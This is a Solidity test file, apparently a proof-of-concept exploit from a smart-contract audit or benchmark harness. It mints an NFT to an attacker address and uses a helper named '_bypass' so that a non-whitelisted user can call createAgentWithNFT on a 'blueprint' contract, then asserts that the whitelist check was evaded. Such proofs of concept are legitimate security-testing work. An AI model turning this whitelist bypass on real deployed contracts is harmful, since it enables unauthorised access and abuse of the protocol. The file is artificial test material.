// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_201_L05_r1 {
    mapping(uint256 => address) private _owners;

    function mint(address to, uint256 tokenId) external {
        _owners[tokenId] = to;
    }

    function ownerOf(uint256 tokenId) external view returns (address) {
        return _owners[tokenId];
    }
}

contract Exploit_201_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SimpleNFT_201_L05_r1 nft = new SimpleNFT_201_L05_r1();
        blueprint.setNFTContractAddress(address(nft));
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = bytes32(uint256(0x1234));
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "server",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.latestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created for non-whitelisted attacker"
        );
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token not marked as Pickup");
    }
}
